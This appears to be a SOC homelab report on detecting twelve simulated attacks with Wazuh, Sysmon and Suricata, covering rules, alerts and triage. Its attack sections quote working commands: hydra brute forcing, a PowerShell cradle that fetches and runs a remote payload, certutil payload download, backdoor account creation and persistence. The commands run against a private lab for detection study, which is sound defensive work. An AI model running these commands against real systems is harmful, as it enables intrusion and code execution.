# Wazuh SOC Homelab — Phase 1–3 Attack Detection & NIDS Report

> **Author:** Jaswanth  
> **Stack:** Wazuh `v4.14.8` (All-in-One) + Sysmon + Real-Time FIM + Suricata `v8.0.9` NIDS  
> **Last Updated:** December 2026  
> **Status:** Phase 3 Complete — Host (`11/12`, `91.7%` — counts Attack 11 via replacement `certutil.exe` `11b` after HTTP beacon `11a` was missed on host) + Network (`2/2` Suricata signatures verified via Rule `86601`)

---

## 1. Executive Summary

This report documents an isolated QEMU/KVM Security Operations Center (SOC) homelab (`192.168.100.0/24`) correlating **host telemetry** and **network intrusion detection** inside **Wazuh v4.14.8**:

- **Phase 1 (Attacks 1–5):** Baseline evaluation across SSH brute force, Nmap scanning, RDP brute force, Mimikatz, and EICAR (`3/5`, `60%`).
- **Phase 2 (Attack 4 Remediation + Attacks 6–12):** Added Sysmon, real-time Linux FIM, and custom rules `100100`–`100110` (`11/12`, `91.7%` host coverage — counting Attack 11 via the replacement `certutil.exe` technique `11b` after the original HTTP C2 beacon `11a` was missed on the host).
- **Phase 3 (Suricata v8.0.9 NIDS):** Added network-layer IDS monitoring `192.168.100.0/24` with `/var/log/suricata/eve.json` ingested into Wazuh via built-in Rule `86601` — closing the **Attack 11a HTTP C2 beacon** blind spot (`sid:1000002`) and adding wire-level **Attack 12 SMB scan** detection (`sid:1000001`).

### Architecture Diagram

```mermaid
flowchart LR
    subgraph HostLayer["Host & Network Endpoints (QEMU/KVM 192.168.100.0/24)"]
        W["win10-victim (192.168.100.81)<br/>• Windows Security Events (4688, 4720, 4625)<br/>• Sysmon (Event ID 13, Event ID 3)<br/>• wazuh-agent"]
        K["kali-attacker (192.168.100.204)<br/>• Attack Tools (nmap, smbclient, HTTP server)<br/>• Wazuh FIM (/etc/crontab)<br/>• Suricata v8.0.9 NIDS (eve.json)<br/>• wazuh-agent"]
    end

    subgraph NetworkFlow["Simulated Traffic"]
        N1["Attack 12: Nmap SMB Scan (:445) + smbclient"]
        N2["Attack 11: HTTP C2 Beacon (GET /beacon :80) & certutil download"]
    end

    subgraph SIEM["Wazuh SOC Server (bercht-2009 | 192.168.100.179)"]
        M["wazuh-manager (Port 1514/tcp)<br/>• local_rules.xml (100100–100110)<br/>• Built-in Suricata decoder (Rule 86601)"]
        I["wazuh-indexer"]
        D["wazuh-dashboard (https://192.168.100.179)"]
    end

    K --> N1 --> W
    W --> N2 --> K
    W -->|"Agent Logs (1514/tcp)"| M
    K -->|"FIM + Suricata eve.json (1514/tcp)"| M
    M --> I --> D
```

### Environment Snapshot

| Host | OS | IP Address | Role |
| :--- | :--- | :--- | :--- |
| `bercht-2009` | Ubuntu 22.04 | `192.168.100.179` | Wazuh `v4.14.8` Manager, Indexer & Dashboard |
| `win10-victim` (`DESKTOP-72VL7SS`) | Windows 10 | `192.168.100.81` | Monitored Windows endpoint |
| `kali-attacker` (`bercht`) | Kali Linux | `192.168.100.204` | Attacker host, Linux agent & PoC Suricata `v8.0.9` sensor |

---

## 2. Host + Network Detection Coverage

| Attack | Technique | Source → Target | MITRE | Host Rule (Level) | Network Rule (Level) | Telemetry | Status |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **1** | SSH Brute Force | `kali` → `127.0.0.1` | `T1110.001` | `5712` (**10**) | — | Linux `sshd` | Detected |
| **2** | Full-Port Nmap SYN Scan (`-p-`) | `kali` → `win10` | `T1046` | `60642`/`67027` (noise) | *Not scoped (see §7)* | Host logs only | Host Gap |
| **3** | RDP Brute Force | `kali` → `win10` | `T1110.001` | Event `4625` | — | Win Security `4625` | Detected |
| **4** | Mimikatz Credential Dumping | `win10` (local) | `T1003` | `100100`, `100101` (**12**) | — | Sysmon `1`, Event `4688` | Remediated |
| **5** | Malware File Drop (EICAR) | `win10` (local) | `T1204.002` | `syscheck` FIM | — | Wazuh FIM | Detected |
| **6** | Encoded PowerShell | `win10` (local) | `T1059.001` | `100103` (**12**) | — | Win Event `4688` | Detected |
| **7** | Scheduled Task Persistence | `win10` (local) | `T1053.005` | `100104` (**10**) | — | Win Event `4688` | Detected |
| **8** | Crontab Persistence | `kali` (local) | `T1053.003` | `550` (**7**), `5402` (**3**) | — | Linux FIM (`realtime`) | Detected |
| **9** | Local Account Creation | `win10` (local) | `T1136.001` | `100105` (**10**) | — | Win Event `4688`/`4720` | Detected |
| **10** | Registry Run-Key Persistence | `win10` (local) | `T1547.001` | `92302` (**6**), `92041` (**10**), `100106` (**12**) | — | Sysmon EID `13` | Detected |
| **11a** | HTTP C2 Beacon (`GET /beacon`) | `win10` → `kali:80` | `T1071.001` | `rule: null` *(gap)* | **`86601`** / `sid:1000002` (**3**) | Sysmon `3` + Suricata | **Closed (NIDS)** |
| **11b** | Ingress Transfer (`certutil.exe`) | `win10` ← `kali:80` | `T1105` | `100109` (**12**) | — | Win Event `4688` | Detected |
| **12** | Attempted SMB Access & Recon (`445/tcp`) | `kali` → `win10:445` | `T1021.002` *(attempted)*, `T1135` | `100110` (**10**) *(any `4625` Type `3`)* | **`86601`** / `sid:1000001` (**3**) | Event `4625` + Suricata | **Host + NIDS** |

> Custom rules reference: [`setup-and-lab-architecture/local_rules.xml`](../setup-and-lab-architecture/local_rules.xml) and [`setup-and-lab-architecture/suricata-local.rules`](../setup-and-lab-architecture/suricata-local.rules).

---

## 3. Phase 3 NIDS Implementation & Verified Alerts (Suricata v8.0.9)

Suricata `v8.0.9` runs in `AF_PACKET` IDS mode on `kali-attacker` (`HOME_NET: "[192.168.100.0/24]"`), writing alerts to `/var/log/suricata/eve.json`, forwarded via `wazuh-agent` (`<log_format>json</log_format>`). Syntax validation via `sudo suricata -T -c /etc/suricata/suricata.yaml -v` confirmed **2 rules loaded, 0 failed**.

### Verified Alerts (`alerts.json` on `bercht-2009`)

| Timestamp | Agent | Wazuh Rule | SID | Signature | Flow |
| :--- | :--- | :---: | :---: | :--- | :--- |
| `2026-12-25T21:24:58.251+0530` | `kali-attacker` | `86601` (Level `3`) | `1000001` | `SOC-LAB Nmap SMB Port 445 Scan Detected` | `192.168.100.204` → `192.168.100.81` |
| `2026-12-25T21:26:36.267+0530` | `kali-attacker` | `86601` (Level `3`) | `1000002` | `SOC-LAB HTTP C2 Beacon GET /beacon Detected` | `192.168.100.81` → `192.168.100.204` |

- **Additional Evidence:** [`alerts.json` `jq` output](../screenshots/phase3-suricata-terminal-alerts-json.png) · [PowerShell beacon + Kali Nmap/HTTP server + `ossec.log`](../screenshots/phase3-suricata-alert-payload.png)

![Phase 3 proof — Suricata Rule 86601 alerts in Wazuh Dashboard](../screenshots/phase3-suricata-dashboard-rule-86601.png)

### Key Troubleshooting Resolved
- **Sysmon EID 3 `rule: null` (Attack 11a):** Temporary `<logall_json>yes</logall_json>` inspection showed `powershell.exe → 192.168.100.204` arrived undecoded (`rule/level/groups: null`). Pivoted host detection to `certutil.exe` (`100109`, `T1105`), closed the beacon gap at the network layer (`sid:1000002`), and reverted `logall_json` to `no`.
- **`smbclient` syntax & access error:** Fixed unclosed quote (`dquote>`) from multi-line paste; `NT_STATUS_ACCESS_DENIED` on anonymous `-N` enumeration is expected Windows 10 behavior.
- **`wazuh-agent` XML error (`1226` / `1230`):** Duplicate closing tag in `/var/ossec/etc/ossec.conf` (2 `<ossec_config>` openings vs. 3 closings). Removing the extra `</ossec_config>` restored clean `eve.json` collection.
- **Manager reachability (`ERROR: 1216`) & HTTP listener:** Started `bercht-2009` (confirmed `1514/tcp` open via `nc -zv`) and launched `python3 -m http.server 80` on `kali-attacker` so the PowerShell `GET /beacon` completed (HTTP `404`).

---

## 4. Incident Investigation Walkthrough & Analyst Template

Standardized Tier 1/2 triage flow applied to the correlated **Attack 12 / Attack 11** chain inside Wazuh:

| Stage | Template Prompt | Case Application (`2026-12-25`, `192.168.100.204` ↔ `192.168.100.81`) |
| :--- | :--- | :--- |
| **1. Alert** | Triggering rule ID, timestamp, sensor/agent, src → dst | `21:24:58` — Rule `86601` (`sid:1000001`, Level `3`) on `kali-attacker`: TCP SYN `192.168.100.204 → 192.168.100.81:445`. Followed at `21:26:36` by `sid:1000002`: HTTP `GET /beacon` `192.168.100.81 → 192.168.100.204:80`. |
| **2. Initial Triage** | Confirm asset roles, check if traffic is authorized, scope time window (±15 min) | Confirmed `192.168.100.81` (`win10-victim`) is a workstation and `192.168.100.204` is an unauthorized peer (no approved scan/change ticket). Pivoted to host logs for both IPs. |
| **3. Evidence Examined** | Network (`eve.json`), Windows Security (`4625`, `4688`), Sysmon (`3`, `13`), FIM | • Suricata `eve.json` / `alerts.json` (`sid:1000001`, `1000002`)<br/>• `win10-victim` Event `4625` Logon Type `3` (Rule `100110`, which matches *any* failed Type `3` logon — not SMB-specific): failed auth during Attack 12 `smbclient` tests for `bercht`, `Administrator`, `backdoor` from `192.168.100.204`; anonymous `smbclient -N` returned `NT_STATUS_ACCESS_DENIED`<br/>• `win10-victim` Event `4688` (Rule `100109`): `certutil.exe -urlcache -split -f http://192.168.100.204/payload.txt C:\Windows\Temp\payload.txt` |
| **4. Findings** | Confirmed behavior vs. unconfirmed/failed attempts | **True Positive — Failed SMB probing + confirmed HTTP beacon & LOLBin staging.** Note: SMB evidence shows **scan and failed auth only** (`4625`); *no* successful SMB logon or lateral movement occurred (and Rule `100110` itself matches any failed Type `3` logon, not SMB specifically). Separate host telemetry confirmed outbound `GET /beacon` (`404`) and `certutil.exe` download attempt. |
| **5. Severity** | Final incident severity & justification | **High / Critical (Escalated to Level `12`)** — network alerts alone are Level `3`, failed network logon (`4625` Type `3`) is Level `10` (`100110`), and confirmed LOLBin ingress (`100109`, `T1105`) escalates overall handling to Critical. |
| **6. Recommended Response** | Containment, eradication, recovery, detection tuning | 1. Isolate `192.168.100.81` and block `192.168.100.204` on host/perimeter firewalls.<br/>2. Delete `C:\Windows\Temp\payload.txt` and clear `certutil` cache.<br/>3. Hunt for persistence (`schtasks`, `HKCU\...\Run`, rogue local accounts) and reset targeted credentials (`bercht`, `Administrator`).<br/>4. Promote high-confidence Suricata SIDs to Level `10`–`12` child rules and add `4625` burst aggregation. |

---

## 5. Alert Severity & Triage Decisions

| Tier / Severity | Rules | Triage Rationale & SLA |
| :--- | :--- | :--- |
| **Level 3–7** *(Contextual / Low–Medium)* | `86601` (raw Suricata), `5402` (`sudo`), `550` (FIM), `92302` | Built-in base signals for correlation and hunting. Low individually because noisy or non-malicious alone; reviewed in queues or elevated via child rules. |
| **Level 10** *(High Priority)* | `5712`, `100104`, `100105`, `100110`, `92041` | Brute force, failed network logons (`4625` Type `3`), scheduled tasks, or rogue account creation — potential tampering or recon (`100110` matches *any* failed Type `3` logon, not SMB alone). Immediate Tier 1/2 validation. |
| **Level 12** *(Critical)* | `100100`, `100101`, `100103`, `100106`, `100109` | High-confidence credential dumping, encoded PowerShell, Run-key persistence, or LOLBin staging. Escalate immediately for containment and scoping. |

> **Tuning Note:** Suricata alerts currently inherit Wazuh's default Level `3` (`86601`). In production, wrap high-confidence SIDs (`1000001`/`1000002`) in custom child rules (`<if_sid>86601</if_sid>`) to promote them to Level `10`–`12`.

---

## 6. Attack Evidence Summary (Phase 1 & Phase 2)

One primary proof screenshot per attack; additional captures live in [`screenshots/`](../screenshots/).

### Attack 1 — SSH Brute Force (`T1110.001`) · Rule `5712` (Level `10`)
- [`01_ssh_bruteforce.sh`](../attacks/01_ssh_bruteforce.sh): `hydra -l lab-user-does-not-exist -P /usr/share/wordlists/rockyou.txt -t 4 ssh://127.0.0.1` — 3 hits on `kali-attacker`.
- More: [baseline](../screenshots/attack1-dashboard-before.png) · [kali cmds](../screenshots/attack1-kali-commands.png) · [detail](../screenshots/attack1-alert-nonexistent-user.png)

![Attack 1 — SSH brute force Rule 5712](../screenshots/attack1-dashboard-alerts.png)

### Attack 2 — Nmap Full-Port SYN Scan (`T1046`) · Host Gap
- [`02_nmap_scan.sh`](../attacks/02_nmap_scan.sh): `nmap -sS -sV -p- 192.168.100.81` — generated only Level `3` OS noise (`60642`/`67027`), motivating Phase 3 NIDS.
- More: [nmap output](../screenshots/attack2-nmap-output.png) · [stealth before](../screenshots/attack2-stealth-scan-before.png) · [victim report](../screenshots/attack2-nmap-victim-report.png) · [dashboard 2](../screenshots/attack2-dashboard-during-scan-2.png)

![Attack 2 — Background telemetry only during full-port scan](../screenshots/attack2-dashboard-during-scan.png)

### Attack 3 — RDP Brute Force (`T1110.001`) · Event `4625`
- [`03_rdp_bruteforce.sh`](../attacks/03_rdp_bruteforce.sh): `hydra -l <winuser> -P /tmp/rdp-wordlist.txt -t 2 -w 3 rdp://192.168.100.81` — attributed `bercht` failures to `192.168.100.204`.
- More: [kali cmds](../screenshots/attack3-kali-commands.png) · [4625 flood](../screenshots/attack3-dashboard-4625-flood.png)

![Attack 3 — Event 4625 detail with attacker IP](../screenshots/attack3-alert-detail-attacker-ip.png)

### Attack 4 — Mimikatz Credential Dumping (`T1003`) · Rules `100100`, `100101` (Level `12`)
- [`04_mimikatz_commands.txt`](../attacks/04_mimikatz_commands.txt): `C:\Windows\Temp\mimikatz.exe` and `cmd.exe /c "echo mimikatz sekurlsa::"` — remediated from Phase 1 `67027` noise.
- More: [Phase 1 console](../screenshots/attack4-mimikatz-console.png) · [Phase 1 dashboard](../screenshots/attack4-dashboard-process-alert.png) · [detail](../screenshots/attack4-alert-detail-process.png) · [Sysmon check](../screenshots/attack4-sysmon-net-verification.png)

![Attack 4 — Rules 100100 and 100101 at Level 12](../screenshots/attack4-remediation-rules-100100-100101.png)

### Attack 5 — EICAR Malware Drop (`T1204.002`) · Wazuh FIM
- [`05_eicar_drop.ps1`](../attacks/05_eicar_drop.ps1): `Invoke-WebRequest -Uri "https://secure.eicar.org/eicar.com.txt" -OutFile C:\Windows\Temp\eicar.txt` — `syscheck` logged creation, deletion, and hashes.

![Attack 5 — FIM detecting EICAR drop](../screenshots/attack5-dashboard-fim-hash.png)

### Attack 6 — Encoded PowerShell (`T1059.001`) · Rule `100103` (Level `12`)
- [`06_encoded_powershell.ps1`](../attacks/06_encoded_powershell.ps1): `powershell.exe -NoP -NonI -W Hidden -enc ...` (decodes to `IEX (New-Object Net.WebClient).DownloadString('http://192.168.100.204:8000/payload.ps1')`).
- More: [baseline 67027](../screenshots/attack6-terminal-baseline-67027.png) · [100103 terminal](../screenshots/attack6-terminal-rule-100103.png)

![Attack 6 — Rule 100103 encoded PowerShell](../screenshots/attack6-dashboard-rule-100103.png)

### Attack 7 — Scheduled Task Persistence (`T1053.005`) · Rule `100104` (Level `10`)
- [`07_scheduled_task_persistence.ps1`](../attacks/07_scheduled_task_persistence.ps1): `schtasks /create /tn "WindowsUpdater" /tr "cmd.exe /c calc.exe" /sc onlogon /f`.
- More: [win10 cmd](../screenshots/attack7-win10-schtasks-cmd.png) · [100104 terminal](../screenshots/attack7-terminal-rule-100104.png)

![Attack 7 — Rule 100104 scheduled task creation](../screenshots/attack7-dashboard-rule-100104.png)

### Attack 8 — Crontab Persistence (`T1053.003`) · Rule `550` (Level `7`)
- [`08_crontab_fim_persistence.sh`](../attacks/08_crontab_fim_persistence.sh): appended test entries to `/etc/crontab` — captured via real-time `syscheck.diff` after baseline scan.
- More: [Rule 550 dashboard](../screenshots/attack8-dashboard-fim-rule-550.png)

![Attack 8 — Rule 550 crontab FIM diff](../screenshots/attack8-terminal-fim-crontab-diff.png)

### Attack 9 — Local Account Creation (`T1136.001`) · Rule `100105` (Level `10`)
- [`09_local_account_creation.ps1`](../attacks/09_local_account_creation.ps1): `net user backdoor P@ssw0rd123! /add` — matched Event `4688` + native Event `4720`.
- More: [win10 cmd](../screenshots/attack9-win10-net-user-cmd.png) · [100105 terminal](../screenshots/attack9-terminal-rule-100105.png)

![Attack 9 — Rule 100105 local account creation](../screenshots/attack9-dashboard-rule-100105.png)

### Attack 10 — Registry Run-Key Persistence (`T1547.001`) · Sysmon EID `13`
- [`10_registry_run_key.ps1`](../attacks/10_registry_run_key.ps1): `reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WazuhTestPersist" /t REG_SZ /d "C:\Windows\System32\calc.exe" /f` — triggered `92302` (L6), `92041` (L10), custom `100106` (L12).
- More: [win10 cmd](../screenshots/attack10-win10-reg-add-cmd.png)

![Attack 10 — Sysmon Event ID 13 Run-key alert](../screenshots/attack10-terminal-sysmon-eid13.png)

### Attack 11b — Ingress Tool Transfer via `certutil.exe` (`T1105`) · Rule `100109` (Level `12`)
- [`11b_certutil_download.ps1`](../attacks/11b_certutil_download.ps1): `certutil.exe -urlcache -split -f http://192.168.100.204/payload.txt C:\Windows\Temp\payload.txt` — 4 alerts logged.
- More: [win10 + kali cmds](../screenshots/attack11-win10-kali-beacon-and-certutil.png) · [`archives.json` + 100109 terminal](../screenshots/attack11-terminal-archives-and-rule-100109.png)

![Attack 11b — Rule 100109 certutil download](../screenshots/attack11-dashboard-rule-100109.png)

### Attack 12 — Attempted SMB Access & Recon (`T1021.002` *attempted*, `T1135`) · Rule `100110` (Level `10`) + Suricata `sid:1000001`
- [`12_smb_lateral_movement.sh`](../attacks/12_smb_lateral_movement.sh): `nmap -p 445 --script smb-enum-shares 192.168.100.81` + `smbclient` auth tests against `ADMIN$` and `C$`.
- **Evidence Scope:** Captured TCP/445 SYN scan (`sid:1000001`) and **failed** authentication (`Event 4625`, Logon Type `3`, Rule `100110`; anonymous `-N` returned `NT_STATUS_ACCESS_DENIED`). **No successful lateral movement or share access occurred.** Note: Rule `100110` only checks `if_sid 60122` + `logonType == 3`, so it fires on *any* failed Windows network logon (not SMB specifically — e.g., WinRM, RPC, or RDP NLA would also trigger it); the deployed rule's description in the Phase 2 screenshot (`Potential SMB lateral movement / failed network logon...`) overclaims its actual detection scope.
- More: [100110 terminal](../screenshots/attack12-terminal-rule-100110.png)

![Attack 12 — Rule 100110 failed network logons (Event 4625, Logon Type 3)](../screenshots/attack12-dashboard-rule-100110.png)

---

## 7. Limitations & Future Work

- **PoC Sensor Placement:** Suricata ran directly on `kali-attacker` as a proof-of-concept sensor. In a realistic SOC design, deploy a **dedicated passive sensor VM** receiving mirrored/SPAN traffic from the virtual switch so attackers cannot tamper with or blind their own monitor.
- **Full-Port Scan Signature:** `sid:1000001` specifically detects TCP/445 SYN scans. Adding a generalized port-sweep threshold rule (or Enabling Emerging Threats ruleset) would close Attack 2's full `-p-` scan gap completely.
- **Additional Hardening:**
  - Rename/narrow Rule `100110` — it currently fires on *any* failed `Event 4625` Logon Type `3`, so rename its description from "SMB lateral movement" to "Failed Windows network logon (Type 3)" and correlate with port `445` / Suricata `sid:1000001` before labeling activity as SMB.
  - Wrap Suricata SIDs in custom Wazuh child rules (`<if_sid>86601</if_sid>`) to raise priority from Level `3` to `10`–`12`.
  - Fix the Sysmon EID `3` parent-rule mapping (`61605` / `sysmon_event3`) and validate with `wazuh-logtest`.
  - Enable Sensitive Privilege Use auditing (`Event 4673`), VirusTotal hash enrichment for FIM, `4625` brute-force aggregation rules, and WDAC/AppLocker restrictions on `certutil.exe`.

---

## 8. Cleanup Checklist & Disclaimer

- **`win10-victim`:** Delete `backdoor` user, `HKCU\...\Run\WazuhTestPersist`, scheduled task `WindowsUpdater`, `C:\Windows\Temp\payload.txt`, and `certutil` cache.
- **`kali-attacker`:** Restore `/etc/crontab.bak` and remove `~/payload.txt`.
- **`bercht-2009`:** Confirm `logall_json` is set to `no` in `/var/ossec/etc/ossec.conf`.

> **Disclaimer:** All activity was performed strictly inside an **isolated, private virtual lab** on systems owned by the author. **No external networks were targeted.**
